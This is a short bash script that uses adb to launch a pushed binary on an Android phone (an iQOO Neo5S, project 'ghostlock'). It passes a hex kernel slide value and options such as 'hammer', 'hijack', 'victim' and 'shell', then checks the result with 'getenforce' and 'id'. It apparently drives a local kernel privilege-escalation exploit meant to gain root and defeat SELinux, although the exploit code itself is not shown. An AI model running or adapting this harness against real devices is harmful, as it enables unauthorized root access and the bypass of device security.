#!/bin/bash
export MSYS_NO_PATHCONV=1
ADB="D:/Data/SDK/Android/platform-tools/adb.exe"
SLIDE="2e0ca00000"
cd "D:/Data/Work/Project/IQOO-Neo5S/ghostlock" || exit 1
echo "start $(date)"
for i in $(seq 1 80); do
  L=$("$ADB" shell cat /proc/loadavg 2>/dev/null | awk '{print int($1)}')
  echo "iter $i load1=$L"
  if [ -n "$L" ] && [ "$L" -lt 6 ]; then echo "LOAD OK"; break; fi
  sleep 5
done
"$ADB" shell "rm -f /data/local/tmp/pr.log; chmod 755 /data/local/tmp/pr; date; /data/local/tmp/pr $SLIDE hammer hijack shape2 sen victim shell ph2=0 ncopy5 shots=25 maxr=8 nph=7 rounds=200 wcpu=6 mcpu=0 kids"
echo "PR RC=$?"
"$ADB" wait-for-device
sleep 8
echo "=== pr.log tail ==="
"$ADB" shell 'cat /data/local/tmp/pr.log; echo; cat /proc/uptime; getenforce; id' 2>&1 | tail -100
echo "done $(date)"
